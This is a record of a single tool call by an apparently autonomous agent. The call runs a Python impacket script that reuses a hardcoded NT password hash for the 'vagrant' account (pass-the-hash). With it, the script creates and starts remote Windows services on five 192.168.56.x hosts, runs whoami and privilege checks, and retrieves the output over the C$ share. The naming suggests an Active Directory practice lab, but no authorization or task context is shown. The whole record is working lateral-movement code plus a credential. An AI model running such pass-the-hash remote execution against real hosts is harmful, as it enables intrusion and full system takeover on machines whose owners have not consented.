# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"cd /tmp \u0026\u0026 timeout 280 python3 - \u003c\u003c'PY'\nimport time, traceback\nfrom binascii import unhexlify\nfrom impacket.smbconnection import SMBConnection\nfrom impacket.dcerpc.v5 import transport, scmr\n\nNT=\"e02bc503339d51f71d913c245d35b50b\"\n\ndef run(ip, tag):\n    out=\"C:\\\\Windows\\\\Temp\\\\%s.txt\" % tag\n    cmd='cmd.exe /c whoami \u003e %s 2\u003e\u00261 \u0026 hostname \u003e\u003e %s \u0026 whoami /priv \u003e\u003e %s 2\u003e\u00261' % (out, out, out)\n    try:\n        s=SMBConnection(ip,ip,sess_port=445,timeout=15); s.login(\"vagrant\",\"\",\"\",\"\",unhexlify(NT))\n        rpc=transport.SMBTransport(ip, 445, r'\\svcctl', smb_connection=s)\n        dce=rpc.get_dce_rpc(); dce.connect(); dce.bind(scmr.MSRPC_UUID_SCMR)\n        sc=scmr.hROpenSCManagerW(dce)['lpScHandle']\n        svc=\"goad%s\" % tag\n        h=scmr.hRCreateServiceW(dce, sc, svc, svc, lpBinaryPathName=cmd, dwStartType=scmr.SERVICE_DEMAND_START)['lpServiceHandle']\n        try:\n            scmr.hRStartServiceW(dce, h)\n        except Exception as e:\n            print(\"  [start]\", type(e).__name__, str(e)[:80], flush=True)\n        time.sleep(5)\n        try: scmr.hRDeleteService(dce, h)\n        except Exception: pass\n        data=b\"\"\n        def cb(d):\n            nonlocal data\n            data+=d\n        s.getFile(\"C$\", \"Windows\\\\Temp\\\\%s.txt\" % tag, cb)\n        print(\"=== %s (%s) ===\" % (ip, tag), flush=True)\n        print(data.decode(\"utf-8\",\"replace\")[:600], flush=True)\n        s.close()\n        return True\n    except Exception as e:\n        print(\"=== %s (%s) FAIL %s %s\" % (ip, tag, type(e).__name__, str(e)[:120]), flush=True)\n        return False\n\nfor ip,tag in [(\"192.168.56.10\",\"s10\"),(\"192.168.56.12\",\"s12\"),(\"192.168.56.23\",\"s23\"),(\"192.168.56.11\",\"s11\"),(\"192.168.56.22\",\"s22\")]:\n    run(ip,tag)\nPY","timeout":340},"identifier":"svcctl_system_all_hosts"}
```

